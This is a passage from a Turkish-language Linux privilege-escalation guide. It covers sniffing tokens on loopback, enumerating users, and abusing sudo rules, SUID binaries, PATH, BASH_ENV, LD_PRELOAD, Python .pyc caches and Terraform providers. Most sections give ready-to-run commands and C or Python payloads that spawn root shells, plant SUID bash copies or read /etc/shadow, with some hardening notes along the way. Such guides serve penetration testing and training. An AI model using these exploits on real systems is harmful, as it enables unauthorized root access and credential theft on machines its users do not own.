timeout 1 tcpdump
```

Hızlı, uygulamalı kontroller:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Loopback (`lo`), istismar sonrası süreçlerde özellikle değerlidir; çünkü birçok yalnızca dahili erişime açık hizmet burada belirteçleri/çerezleri/kimlik bilgilerini açığa çıkarır:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Şimdi yakalayın, daha sonra ayrıştırın:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Kullanıcılar

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Genel Numaralandırma

**Kimin** olduğunuzu, hangi **ayrıcalıklara** sahip olduğunuzu, sistemlerde hangi **kullanıcıların** bulunduğunu, hangilerinin **oturum açabildiğini** ve hangilerinin **root ayrıcalıklarına** sahip olduğunu kontrol edin:

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>Yüksek UID

Bazı Linux sürümleri, **UID > INT_MAX** olan kullanıcıların ayrıcalıklarını yükseltmesine olanak tanıyan bir hatadan etkilenmişti. Daha fazla bilgi: [burada](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [burada](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) ve [burada](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
Şunu kullanarak **istismar edin** : **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Gruplar

Size root ayrıcalıkları sağlayabilecek bir **grubun üyesi** olup olmadığınızı kontrol edin:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Pano

Panoda ilginç bir şey olup olmadığını kontrol edin (mümkünse)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Parola İlkesi

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Bilinen parolalar

Ortamda **bildiğiniz herhangi bir parola** varsa, parolayı kullanarak **her kullanıcı olarak oturum açmayı deneyin** .

### <span class="translation-source-anchor" id="su-brute"></span>Su ile kaba kuvvet

Çok fazla gürültü çıkarmayı dert etmiyorsanız ve bilgisayarda `su` ile `timeout` ikilileri mevcutsa, [su-bruteforce](https://github.com/carlospolop/su-bruteforce) kullanarak kullanıcı parolalarını kaba kuvvetle deneyebilirsiniz.\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) de `-a` parametresiyle kullanıcı parolalarını kaba kuvvetle denemeye çalışır.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Yazılabilir PATH kötüye kullanımı

### <span class="translation-source-anchor" id="path-1"></span>$PATH

$PATH içindeki bir klasöre **yazabildiğinizi** fark ederseniz, ayrıcalıklarınızı **yazılabilir klasörün içine arka kapı oluşturarak** başka bir kullanıcı tarafından çalıştırılacak bir komutun adıyla yükseltebilirsiniz farklı bir kullanıcı (ideal olarak root) tarafından çalıştırılacak ve $PATH içinde yazılabilir klasörünüzden **önce gelen bir klasörden yüklenmeyen** bir komutun adıyla.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO ve SUID

Bazı komutları sudo kullanarak çalıştırmanıza izin verilmiş olabilir ya da bu komutlarda suid biti ayarlanmış olabilir. Şunu kullanarak kontrol edin:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Bazı **beklenmedik komutlar dosyaları okumanıza ve/veya yazmanıza, hatta komut çalıştırmanıza olanak tanır**.<sup>[[8]](#references)</sup> Örneğin:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Sudo yapılandırması, bir kullanıcının başka bir kullanıcının parolasını bilmeden o kullanıcının ayrıcalıklarıyla bazı komutları çalıştırmasına izin verebilir.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

Bu örnekte `demo` kullanıcısı `root` olarak `vim` çalıştırabilir; artık root dizinine bir ssh anahtarı ekleyerek ya da `sh` çağırarak kabuk elde etmek çok kolaydır.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Bir sudo betiğinde tırnak içine alınmamış Bash karşılaştırması

Bash'te `[[ "$protected" == $candidate ]]` ifadesinin sağ tarafı bir kalıptır. Root yetkisiyle çalışabilen bir sudo betiği `candidate` değişkenini çağıranın kontrolündeki bir dosyadan dolduruyorsa, `prefix*` gibi bir değer korunan dizenin başlangıcıyla eşleşebilir. Farklı başarı ve hata yolları daha sonra bir önek oracle'ı açığa çıkarabilir. Gerçek eşitlik amaçlandığında sağ tarafı tırnak içine alın (`[[ "$protected" == "$candidate" ]]`). Tırnak içine alınmamış bir karşılaştırmayı istismar edilebilir saymadan önce gerçek sudo bağımsız değişkenlerini, girdinin kaynağını ve gözlemlenebilir dallanma davranışını inceleyin. [GNU Bash kılavuzu](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) bu kalıp davranışını tanımlar.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>sudo altında PrusaSlicer proje dosyaları

`prusaslicer` veya `prusa-slicer` için verilen, kısıtlamasız ve root yetkisi sağlayan bir sudo izni, çağıran kişi dilimlenecek `.3mf` projesini seçebiliyorsa incelenmelidir. Bir projede G-code dışa aktarılırken çalışan bir son işleme betiği bulunabilir; özel olarak hazırlanmış projeler, 2.6.1'e kadar olan PrusaSlicer sürümlerinde komut çalıştırabilir ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Yetki sınırına erişilebildiği sonucuna varmadan önce etkin sudo kuralını, ikili dosyanın sürümünü ve üretici yamalarını, projenin kaynağını ve ilgili dışa aktarma yolunun çalışıp çalışmadığını doğrulayın. Sabit bir proje argümanı veya etkin `NOEXEC` ilkesi sonucu değiştirebilir. Dilimleyicinin yalnızca kurulu olduğunu görmek, bir ayrıcalık yükseltme yolu bulunduğunu kanıtlamaz.

### SETENV

Bu yönerge, kullanıcının bir şeyi çalıştırırken **bir ortam değişkeni ayarlamasına** olanak tanır:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

**HTB Admirer makinesine dayanan** bu örnek, betiği root olarak çalıştırırken rastgele bir Python kütüphanesini yüklemek için **PYTHONPATH ele geçirmesine** karşı **savunmasızdı** :

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Sudo izni olan Python içe aktarımlarında yazılabilir `__pycache__` / `.pyc` zehirlemesi

**Sudo ile çalıştırılabilen bir Python betiği** , paket dizininde **yazılabilir bir `__pycache__`** bulunan bir modülü içe aktarıyorsa, önbelleğe alınmış `.pyc` dosyasını değiştirip sonraki içe aktarmada ayrıcalıklı kullanıcı olarak kod çalıştırabilirsiniz.<sup>[[30]](#references)</sup>

- İşe yaramasının nedeni:
  - CPython bayt kodu önbelleklerini `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup> içine kaydeder.
  - Yorumlayıcı, **başlığı** (kaynakla ilişkili sihirli sayı + zaman damgası/hash meta verileri) doğrular, ardından bu başlıktan sonra saklanan serileştirilmiş kod nesnesini çalıştırır.
  - Dizin yazılabilir olduğundan önbelleğe alınmış dosyayı **silebilir ve yeniden oluşturabilirseniz** , root'a ait ancak yazılamayan bir `.pyc` dosyası yine de değiştirilebilir.
- Tipik yol:
  - `sudo -l`, root olarak çalıştırabileceğiniz bir Python betiğini veya sarmalayıcıyı gösterir.
  - Bu betik `/opt/app/`, `/usr/local/lib/...` vb. konumlardan yerel bir modülü içe aktarır.
  - İçe aktarılan modülün `__pycache__` dizini kullanıcınız veya herkes tarafından yazılabilir.

Hızlı tarama:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Ayrıcalıklı betiği inceleyebiliyorsanız, içe aktarılan modülleri ve önbellek yollarını belirleyin:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Kötüye kullanım iş akışı:

1. Python'ın henüz mevcut değilse gerçek önbellek dosyasını oluşturması için sudo ile çalıştırılabilen betiği bir kez çalıştırın.
2. Gerçek `.pyc` dosyasının ilk 16 baytını okuyup zehirlenmiş dosyada yeniden kullanın.
3. Bir yük kod nesnesi derleyin, `marshal.dumps(...)` ile serileştirin, özgün önbellek dosyasını silin ve özgün başlığı kendi kötü amaçlı bayt kodunuzla birleştirerek yeni dosyayı oluşturun.
4. İçe aktarma işleminin yükünüzü root olarak çalıştırması için sudo izni olan betiği yeniden çalıştırın.

Önemli notlar:

- Özgün başlığı yeniden kullanmak önemlidir; çünkü Python önbellek üstverilerini kaynak dosyayla karşılaştırır, bayt kodu gövdesinin kaynakla gerçekten eşleşip eşleşmediğini denetlemez.
- Bu, özellikle kaynak dosya root’a ait olup yazılamazken dosyanın bulunduğu `__pycache__` dizini yazılabilir olduğunda kullanışlıdır.
- `PYTHONDONTWRITEBYTECODE=1` ve `python -B`, Python’un yeni `.pyc` dosyaları yazmasını engeller; ancak önceden var olan, geçerli ve saldırgan tarafından değiştirilmiş bir önbelleği yüklemesini **engellemez** . Kritik sınır, daha düşük ayrıcalıklı bir kullanıcının, ayrıcalıklı içe aktarma işleminin kabul edeceği bir önbelleği değiştirip değiştiremeyeceğidir. Python, önbelleğe alınmış bayt kodunu yüklemeden önce zaman damgası/boyut veya karma üstverilerini denetler. [Python içe aktarma başvurusuna](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) ve [komut satırı belgelerine](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE) bakın.

Asgari kavram kanıtı taslağı:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Ayrıcalıklı Python içe aktarma yolundaki hiçbir dizinin, `__pycache__` dâhil, düşük ayrıcalıklı kullanıcılar tarafından yazılabilir olmadığından emin olun.
- Mevcut `.pyc` dosyaları dâhil, önbellek dizinlerinin sahipliğini ve izinlerini denetleyin. Bayt kodu yazmayı devre dışı bırakmak yeni önbelleklerin oluşturulmasını azaltabilir, ancak değiştirilebilir mevcut bir önbelleği etkisiz hâle getirmez.
- Yazılabilir yerel Python modüllerini ve yazılabilir önbellek dizinlerini, root tarafından çalıştırılan yazılabilir kabuk betikleri veya paylaşılan kütüphaneler gibi değerlendirin.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>sudo env_keep aracılığıyla korunan BASH_ENV → root kabuğu

sudoers `BASH_ENV` değişkenini koruyorsa (ör. `Defaults env_keep+="ENV BASH_ENV"`), izin verilen bir komutu çağırdığınızda Bash’in etkileşimsiz başlatma davranışından yararlanarak root olarak rastgele kod çalıştırabilirsiniz.<sup>[[24]](#references)</sup>

- Neden işe yarar: Etkileşimsiz kabuklarda Bash, hedef betiği çalıştırmadan önce `$BASH_ENV` değerini değerlendirir ve belirtilen dosyayı kaynak olarak yükler. Birçok sudo kuralı bir betiğin veya kabuk sarmalayıcısının çalıştırılmasına izin verir. `BASH_ENV` sudo tarafından korunuyorsa dosyanız root ayrıcalıklarıyla kaynak olarak yüklenir.<sup>[[23]](#references)</sup>

- Requirements:
  - Çalıştırabileceğiniz bir sudo kuralı (`/bin/bash`’i etkileşimsiz çağıran herhangi bir hedef veya herhangi bir bash betiği).
  - `BASH_ENV`, `env_keep` içinde bulunuyor (`sudo -l` ile kontrol edin).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - `BASH_ENV` (ve `ENV`) değişkenlerini `env_keep` listesinden çıkarın; tercihen `env_reset` kullanın.
  - sudo ile çalıştırılmasına izin verilen komutlar için kabuk sarmalayıcılarından kaçının; asgari işlevli ikili dosyalar kullanın.
  - Korunan ortam değişkenleri kullanıldığında sudo G/Ç günlük kaydını ve uyarıları değerlendirin.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Korunan HOME ile sudo üzerinden Terraform (!env_reset)

sudo, Terraform’un daha ayrıcalıklı bir kullanıcı olarak çalıştırılmasına izin veriyorsa, `!env_reset` bu özel kural kapsamında hangi ortam değişkenlerinin gerçekten korunduğunu kontrol etmeniz gerektiğine işaret eder. Çağıranın yazabildiği bir `.terraformrc` veya `terraform.rc` dosyasını etkin CLI yapılandırması saymadan önce, etkin `HOME` değerini veya `TF_CLI_CONFIG_FILE` ayarını doğrulayın. Bir `provider_installation.dev_overrides` girdisi yalnızca sabit Terraform komutu söz konusu sağlayıcıyı yüklerse ve çağıran kişi yürütülebilir dosyayı seçilen dizine yerleştirebiliyorsa önem taşır.<sup>[[25]](#references)</sup>

- Gerekli sağlayıcıyı yazılabilir bir dizine yönlendirin ve sağlayıcı adıyla (ör. `terraform-provider-examples`) adlandırılmış kötü amaçlı bir eklenti bırakın:

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform Go eklenti el sıkışması başarısız olur, ancak kapanmadan önce yükü root olarak çalıştırır ve geride bir SUID kabuğu bırakır.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>TF_VAR geçersiz kılmaları + sembolik bağlantı doğrulamasını atlatma

Terraform değişkenleri, belirli sudo kuralı bunları koruyorsa `TF_VAR_<name>` ortam değişkenleri aracılığıyla sağlanabilir. Kaynak sembolik bağlantısının **okunması** için ayrıca bağlantıyı izleyen ve korumalı sonucu çağıranın okuyabileceği bir hedefe kopyalayan bir sağlayıcı gerekir. Hedef sembolik bağlantısına **yazmak** için ayrı olarak, çağıranın denetimindeki bir hedef girdisi ve yazma sırasında bu bağlantıyı izleyen ayrıcalıklı bir sağlayıcı gerekir; daha sonra çalışacak bir görev bunun olası sonuçlarından yalnızca biridir. Bu yollardan herhangi birini denemeden önce tam sudo yetkisini, ilgili `.tf` dosyalarını, seçili CLI yapılandırmasını ve yol sahipliğini `sudo -l`, `stat` ve `readlink` gibi salt okunur komutlarla inceleyin. `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` gibi zayıf sözdizimsel doğrulamalar sembolik bağlantıları çözümlemez:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform sembolik bağlantıyı çözümler ve gerçek `/root/root.txt` dosyasını saldırganın okuyabileceği bir hedefe kopyalar. Aynı yöntem, hedef sembolik bağlantıları önceden oluşturarak ayrıcalıklı yollara **yazmak** için de kullanılabilir (ör. sağlayıcının hedef yolunu `/etc/cron.d/` içindeki bir konuma yönlendirmek).

### <span class="translation-source-anchor" id="requiretty--requiretty"></span>TTY gerektir / !TTY gerektir

Bazı eski dağıtımlarda sudo, sudo'nun yalnızca etkileşimli bir TTY'den çalışmasını zorunlu kılan `requiretty` ile yapılandırılabilir. `!requiretty` ayarlanmışsa (veya seçenek yoksa), sudo ters kabuklar, cron işleri ya da betikler gibi etkileşimli olmayan bağlamlardan çalıştırılabilir.

```bash
Defaults !requiretty
```

Bu tek başına doğrudan bir güvenlik açığı değildir, ancak tam bir PTY gerektirmeden sudo kurallarının kötüye kullanılabileceği durumları genişletir.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / güvenli olmayan secure_path → PATH ele geçirme

`sudo -l` çıktısında `env_keep+=PATH` veya saldırganın yazabildiği girdiler içeren bir `secure_path` görünüyorsa (ör. `/home/<user>/bin`), sudo ile çalıştırılmasına izin verilen hedefteki tam yolu belirtilmemiş harici bir komut gölgelenebilir.<sup>[[3]](#references)</sup> Etkin bir `secure_path` değerinin bulunmaması da, komutun sudo ortamı çağıranın denetimindeki bir değeri koruyorsa **gözden geçirilmelidir** : çağıranın denetimindeki `PATH`; bulunmaması, bunun korunduğunu tek başına kanıtlamaz. İzin verilen betiği çalıştırmadan okuyun; ardından tam RunAs ve bağımsız değişken kuralını, etkin komut arama yolunu ve komut adıyla eşleşen daha önce gelen, yazılabilir ve içinden geçilebilir bir dizin olup olmadığını doğrulayın. Kimlik doğrulama, `NOEXEC`, kabuk yerleşikleri ve mutlak komut yolları sonucu değiştirebilir.

- Gereksinimler: mutlak yol kullanmadan komut çağıran bir betiği/ikiliyi (`free`, `df`, `ps` vb.) çalıştıran bir sudo kuralı (çoğunlukla `NOPASSWD`) ve önce aranan yazılabilir bir PATH girdisi.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Sudo yürütmesinde yolları atlatma
Diğer dosyaları okumak veya **sembolik bağlantılar** kullanmak için **atlayın** . Örneğin sudoers dosyasında: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Bir **joker karakter** (\*) kullanılırsa iş daha da kolaylaşır:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Karşı önlemler**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Komut yolu belirtilmeyen Sudo komutu/SUID ikilisi

Tek bir komuta **sudo izni** **yol belirtilmeden** verilmişse: _hacker10 ALL= (root) less_ PATH değişkenini değiştirerek bunu istismar edebilirsiniz.

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Bu teknik, bir **suid** ikilisi **başka bir komutu, yolunu belirtmeden çalıştırıyorsa da kullanılabilir (tuhaf bir SUID ikilisinin içeriğini her zaman** _**strings**_ **ile kontrol edin)**.

[Çalıştırmaya yönelik yük örnekleri.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Komut yolu belirtilmiş SUID ikilisi

**suid** ikilisi **başka bir komutu yolunu belirterek çalıştırıyorsa**, suid dosyasının çağırdığı komutla aynı adı taşıyan bir **işlev dışa aktarmayı** deneyebilirsiniz.

Örneğin, bir suid ikilisi _**/usr/sbin/service apache2 start**_ komutunu çağırıyorsa işlevi oluşturup dışa aktarmayı deneyin:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Ardından suid ikilisini çağırdığınızda bu işlev çalıştırılır.

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Özel SUID kopyalama sarmalayıcıları

Kaynak ve hedef yollarını kabul eden, kök kullanıcıya ait bir SUID aracı iki farklı güven sınırını aşabilir. Herhangi bir bağımsız değişkenden bir kabuk komutu oluşturuyorsa (örneğin, oluşturulmuş bir `cp` komutunu `system()` işlevine geçiriyorsa), kabuk meta karakterleri etkili ayrıcalıklarıyla başka bir komut çalıştırabilir. Bir kabuk kullanmadan `cp` komutunu güvenli biçimde çağırsaydı bile, kısıtlanmamış bir hedef `/etc/passwd` gibi dosyalara ayrıcalıklı erişimle istenen içeriğin yazılmasına olanak tanıyabilir. Sarmalayıcının bağımsız değişkenleri işleme biçimini, etkili UID davranışını, hedef kısıtlamalarını ve kopyalanan dosyanın içeriğinin çağıran tarafından belirlenip belirlenemediğini inceleyin; genel bir `cp` hatası ya da tek başına SUID biti, bu yollardan herhangi birinin varlığını kanıtlamaz. Herhangi bir manuel test yapmadan önce ikili dosyayı ve izinleri pasif biçimde listeleyin.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>SUID sarmalayıcı tarafından çalıştırılan yazılabilir betik

Özel uygulamalardaki yaygın bir yanlış yapılandırma, betiğin kendisi düşük ayrıcalıklı kullanıcılar tarafından yazılabilirken bir betiği çalıştıran, kök kullanıcıya ait SUID ikili sarmalayıcıdır.

Tipik yöntem:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

`/usr/local/bin/backup.sh` yazılabiliyorsa yük komutlarını dosyanın sonuna ekleyip SUID sarmalayıcıyı çalıştırabilirsiniz:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Hızlı kontroller:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Bu saldırı yolu, özellikle `/usr/local/bin` içinde bulunan "maintenance"/"backup" sarmalayıcılarında yaygındır.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD ve **LD_LIBRARY_PATH**

**LD_PRELOAD** ortam değişkeni, standart C kitaplığı (`libc.so`) da dahil olmak üzere diğer tüm kitaplıklardan önce yükleyici tarafından yüklenmesi için bir veya daha fazla paylaşılan kitaplığı (.so dosyaları) belirtmek üzere kullanılır. Bu işleme kitaplık ön yüklemesi denir.

Ancak sistem güvenliğini korumak ve bu özelliğin, özellikle **suid/sgid** yürütülebilir dosyalarla istismar edilmesini önlemek için sistem belirli koşullar uygular:

- Gerçek kullanıcı kimliğinin (_ruid_) etkili kullanıcı kimliğiyle (_euid_) eşleşmediği yürütülebilir dosyalarda yükleyici **LD_PRELOAD** değişkenini yok sayar.
- suid/sgid özellikli yürütülebilir dosyalarda yalnızca standart yollarda bulunan ve kendileri de suid/sgid özellikli olan kitaplıklar önceden yüklenir.

`sudo` ile komut çalıştırma yetkiniz varsa ve `sudo -l` çıktısında **env_keep+=LD_PRELOAD** ifadesi yer alıyorsa ayrıcalık yükseltme gerçekleşebilir. Bu yapılandırma, **LD_PRELOAD** ortam değişkeninin korunmasına ve komutlar `sudo` ile çalıştırıldığında bile tanınmasına olanak tanır; bu da yükseltilmiş ayrıcalıklarla rastgele kod çalıştırılmasına yol açabilir.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

**/tmp/pe.c** olarak kaydedin

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Ardından şu komutu kullanarak **derleyin** :

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Son olarak, şu komutu çalıştırarak **ayrıcalıkları yükseltin**

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Saldırgan, kitaplıkların aranacağı yolu belirlediği için **LD_LIBRARY_PATH** ortam değişkenini denetleyebiliyorsa benzer bir ayrıcalık yükseltme açığından yararlanabilir.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID ikilisi – .so enjeksiyonu

Alışılmadık görünen **SUID** izinlerine sahip bir ikiliyle karşılaştığınızda, **.so** dosyalarını doğru şekilde yükleyip yüklemediğini denetlemek iyi bir uygulamadır. Bu, aşağıdaki komut çalıştırılarak denetlenebilir:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Örneğin, _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ gibi bir hatayla karşılaşılması, olası bir istismara işaret eder.

Bunu istismar etmek için, aşağıdaki kodu içeren, örneğin _"/path/to/.config/libcalc.c"_ adlı bir C dosyası oluşturun:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Bu kod, derlenip çalıştırıldığında dosya izinlerini değiştirerek ve yükseltilmiş ayrıcalıklarla bir kabuk çalıştırarak ayrıcalıkları yükseltmeyi amaçlar.

Yukarıdaki C dosyasını şu komutla paylaşılan nesne (.so) dosyasına derleyin:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Son olarak, etkilenen SUID ikilisinin çalıştırılması istismarı tetikleyerek sistemin ele geçirilmesine yol açabilir.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Paylaşılan Nesne Ele Geçirme

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Artık yazma iznine sahip olduğumuz bir klasörden kitaplık yükleyen bir SUID ikilisi bulduğumuza göre, gerekli adı kullanarak bu klasörde kitaplığı oluşturalım:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Şöyle bir hata alırsanız:

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

bu, oluşturduğunuz kitaplığın `a_function_name` adlı bir işleve sahip olması gerektiği anlamına gelir.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io), saldırganların yerel güvenlik kısıtlamalarını aşmak için istismar edebileceği Unix ikililerinin derlenmiş bir listesidir. [**GTFOArgs**](https://gtfoargs.github.io/) ise yalnızca bir komuta **bağımsız değişken enjekte edebildiğiniz** durumlar için aynı işlevi görür.

Proje; kısıtlanmış kabuklardan çıkmak, ayrıcalıkları yükseltmek veya korumak, dosya aktarmak, bind ve ters kabuklar başlatmak ve diğer istismar sonrası görevleri kolaylaştırmak için kötüye kullanılabilecek Unix ikililerinin meşru işlevlerini derler.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

